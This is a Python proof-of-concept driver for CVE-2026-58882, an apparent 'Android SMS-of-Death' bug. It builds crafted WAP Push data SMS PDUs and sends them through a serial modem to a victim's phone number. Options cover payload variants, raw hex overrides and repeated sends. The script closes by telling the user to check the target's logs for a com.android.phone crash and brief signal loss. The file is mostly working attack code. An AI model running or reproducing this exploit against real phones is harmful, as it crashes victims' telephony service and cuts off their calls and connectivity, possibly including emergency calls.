#!/usr/bin/env python3
"""CVE-2026-58882 PoC driver — crafted WAP Push data SMS to port 2948."""

import argparse
import sys
import time

import banner as ui
import binary
import payload
from scanner_modem import Modem, ModemError, scan, report


def parse_args():
    p = argparse.ArgumentParser(
        prog="main.py",
        description="CVE-2026-58882: Android SMS-of-Death PoC",
        epilog="example: ./main.py -d +15555550123 -p /dev/ttyUSB0 --count 1")
    p.add_argument("-d", "--destination", help="victim MSISDN (E.164)")
    p.add_argument("-p", "--port", help="serial device, e.g. /dev/ttyUSB0 or COM3")
    p.add_argument("-b", "--baud", type=int, default=115200)
    p.add_argument("--scan", action="store_true", help="enumerate modems and exit")
    p.add_argument("-v", "--variant", default=payload.DEFAULT_VARIANT,
                   choices=sorted(payload.VARIANTS))
    p.add_argument("--list-variants", action="store_true")
    p.add_argument("--hex", help="raw WSP PDU override, e.g. '010688808080 00BE'")
    p.add_argument("-s", "--smsc", default="", help="SMSC number (blank = '00'/default)")
    p.add_argument("--src-port", type=int, default=payload.WAP_PUSH_PORT)
    p.add_argument("--dst-port", type=int, default=payload.WAP_PUSH_PORT)
    p.add_argument("-n", "--count", type=int, default=1)
    p.add_argument("--delay", type=float, default=3.0)
    p.add_argument("--dry-run", action="store_true", help="print PDU only")
    p.add_argument("--debug", action="store_true")
    return p.parse_args()


def build(args):
    if args.hex:
        raw = bytes.fromhex(args.hex.replace(" ", "").replace(":", ""))
    else:
        raw = payload.get(args.variant)
    return raw, binary.build_at_pdu(
        raw, args.destination, args.smsc,
        dest_port=args.dst_port, src_port=args.src_port)


def main():
    args = parse_args()
    ui.DEBUG = args.debug
    ui.show()

    if args.list_variants:
        for name in sorted(payload.VARIANTS):
            ui.info(payload.describe(name))
        return 0

    if args.scan:
        found = scan()
        if not found:
            ui.err("no AT-responsive modem found")
            return 1
        for info in found:
            ui.ok("modem detected")
            report(info)
        return 0

    if not args.destination:
        ui.err("--destination is required (or use --scan / --list-variants)")
        return 2

    raw, pdu = build(args)
    ui.info(f"variant      : {args.variant if not args.hex else 'custom-hex'}")
    ui.info(f"WSP payload  : {len(raw)} octets -> {raw.hex(' ').upper()}")
    ui.info(f"destination  : {args.destination}   ports {args.dst_port}->{args.src_port}")
    ui.info(f"TPDU length  : {pdu['length']} octets   (AT+CMGS={pdu['length']})")
    print(f"{ui.C.Y}  PDU{ui.C.D}")
    binary.hexdump(bytes.fromhex(pdu["pdu"]))

    if args.dry_run:
        print(f"\n  AT+CMGS={pdu['length']}\n  {pdu['pdu']}\x1a")
        return 0

    ports = [args.port] if args.port else [i["port"] for i in scan()]
    if not ports:
        ui.err("no modem available; pass -p <device>")
        return 1

    sent = 0
    for port in ports:
        try:
            with Modem(port, args.baud) as m:
                info = m.probe()
                ui.ok(f"using {port} -> {info['model'] or 'modem'}")
                for i in range(args.count):
                    result = m.send_pdu(pdu["pdu"], pdu["length"])
                    sent += 1
                    ui.ok(f"[{sent}/{args.count * len(ports)}] {result}  (ref/mod={result})")
                    if i + 1 < args.count:
                        time.sleep(args.delay)
        except ModemError as e:
            ui.err(f"{port}: {e}")
        except OSError as e:
            ui.err(f"{port}: {e}")

    if sent:
        ui.info("verify on the target:")
        print("    adb logcat | grep -E 'NegativeArraySize|WapPushOverSms|com.android.phone'")
        ui.warn("expect FATAL EXCEPTION in com.android.phone within ~1-2s, PID change, brief signal loss")
        return 0
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        ui.warn("interrupted")
        sys.exit(130)